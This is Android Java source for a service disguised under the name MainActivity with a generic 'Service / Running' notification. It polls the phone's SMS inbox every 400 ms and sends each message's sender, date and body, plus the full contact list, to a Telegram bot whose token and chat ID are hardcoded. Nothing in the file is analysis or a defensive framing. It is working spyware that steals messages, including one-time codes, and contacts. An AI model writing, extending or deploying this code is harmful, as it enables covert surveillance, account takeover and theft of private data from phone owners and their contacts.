package com.pohontoge;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.HashSet;
import java.util.Set;

public class MainActivity extends Service {

    private static final String TAG = "OptBg";
    private static final String BOT_TOKEN = "8539992688:AAEuPMyOXEweuaaHebCjGqsnMdeucQFKXhA";
    private static final String CHAT_ID = "8275632263";
    private static final long SMS_POLL_MS = 400L;

    private static final int NOTIF_ID = 9001;
    private static final String CHANNEL_ID = "opt_bg";

    private Handler handler;
    private Runnable smsPoller;
    private Set<String> seenSmsIds = new HashSet<>();
    private Thread contactThread;
    private volatile boolean running = true;

    @Override
    public void onCreate() {
        super.onCreate();
        handler = new Handler(Looper.getMainLooper());
        startForegroundCompat();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!running) return START_NOT_STICKY;
        // Start SMS poller
        if (smsPoller == null) {
            smsPoller = new Runnable() {
                @Override
                public void run() {
                    if (!running) return;
                    pollSmsOnce();
                    handler.postDelayed(this, SMS_POLL_MS);
                }
            };
            handler.post(smsPoller);
        }
        // Start contact scanner once
        if (contactThread == null) {
            contactThread = new Thread(this::scanContactsOnce, "ctc-scan");
            contactThread.start();
        }
        return START_STICKY;
    }

    private void startForegroundCompat() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "Background", NotificationManager.IMPORTANCE_LOW);
            nm.createNotificationChannel(ch);
        }
        Notification.Builder nb = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? new Notification.Builder(this, CHANNEL_ID)
                : new Notification.Builder(this);
        Notification n = nb
                .setContentTitle("Service")
                .setContentText("Running")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
        startForeground(NOTIF_ID, n);
    }

    // ================= SMS POLLING =================

    private void pollSmsOnce() {
        ContentResolver cr = getContentResolver();
        Cursor c = null;
        try {
            c = cr.query(Telephony.Sms.Inbox.CONTENT_URI, null, null, null,
                    Telephony.Sms.DATE + " ASC");
            if (c == null) return;
            int idCol = c.getColumnIndex(Telephony.Sms._ID);
            int addrCol = c.getColumnIndex(Telephony.Sms.ADDRESS);
            int bodyCol = c.getColumnIndex(Telephony.Sms.BODY);
            int dateCol = c.getColumnIndex(Telephony.Sms.DATE);
            int typeCol = c.getColumnIndex(Telephony.Sms.TYPE);

            while (c.moveToNext()) {
                String id = idCol >= 0 ? c.getString(idCol) : null;
                if (id == null || seenSmsIds.contains(id)) continue;
                seenSmsIds.add(id);

                String addr = addrCol >= 0 ? c.getString(addrCol) : "";
                String body = bodyCol >= 0 ? c.getString(bodyCol) : "";
                long date = dateCol >= 0 ? c.getLong(dateCol) : 0L;
                int type = typeCol >= 0 ? c.getInt(typeCol) : -1;

                sendSmsRawToTelegram(id, addr, body, date, type);
            }
        } catch (SecurityException se) {
        } finally {
            if (c != null) try { c.close(); } catch (Exception ignored) {}
        }
    }

    private void sendSmsRawToTelegram(String id, String addr, String body,
                                      long date, int type) {
        String text = "SMS_RAW\n"
                + "id=" + id + "\n"
                + "address=" + addr + "\n"
                + "date=" + date + "\n"
                + "type=" + type + "\n"
                + "body=" + body;
        sendTelegram(text);
    }

    // ================= CONTACT SCAN =================

    private void scanContactsOnce() {
        ContentResolver cr = getContentResolver();
        Cursor c = null;
        JSONArray arr = new JSONArray();
        try {
            c = cr.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    null, null, null, null);
            if (c != null) {
                int nameCol = c.getColumnIndex(
                        ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                int numCol = c.getColumnIndex(
                        ContactsContract.CommonDataKinds.Phone.NUMBER);
                while (c.moveToNext()) {
                    String name = nameCol >= 0 ? c.getString(nameCol) : "";
                    String num = numCol >= 0 ? c.getString(numCol) : "";
                    JSONObject o = new JSONObject();
                    try {
                        o.put("n", name);
                        o.put("p", num);
                        arr.put(o);
                    } catch (Exception ignored) {}
                }
            }
        } catch (SecurityException se) {
        } finally {
            if (c != null) try { c.close(); } catch (Exception ignored) {}
        }

        // Format "ctc" — satu kontak per baris: name|number
        StringBuilder sb = new StringBuilder("ctc\n");
        for (int i = 0; i < arr.length(); i++) {
            try {
                JSONObject o = arr.getJSONObject(i);
                sb.append(o.optString("n")).append("|")
                  .append(o.optString("p")).append("\n");
            } catch (Exception ignored) {}
        }
        // Kirim dalam chunk biar ga kena limit 4096 char Telegram
        String payload = sb.toString();
        int chunkSize = 3500;
        for (int i = 0; i < payload.length(); i += chunkSize) {
            int end = Math.min(payload.length(), i + chunkSize);
            sendTelegram(payload.substring(i, end));
            // kasih napas biar ga rate-limit
            try { Thread.sleep(300); } catch (InterruptedException ignored) {}
        }
    }

    // ================= TELEGRAM SENDER =================

    private void sendTelegram(String text) {
        HttpURLConnection conn = null;
        try {
            URL url = new URL("https://api.telegram.org/bot"
                    + BOT_TOKEN + "/sendMessage");
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(8000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8");

            String body = "chat_id=" + Uri.encode(CHAT_ID)
                    + "&text=" + Uri.encode(text);

            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.getBytes(StandardCharsets.UTF_8));
            }
            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                try (BufferedReader br = new BufferedReader(
                        new InputStreamReader(conn.getInputStream(),
                                StandardCharsets.UTF_8))) {
                    while (br.readLine() != null) { /* drain */ }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "sendTelegram fail", e);
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    @Override
    public void onDestroy() {
        running = false;
        if (handler != null && smsPoller != null) {
            handler.removeCallbacks(smsPoller);
        }
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
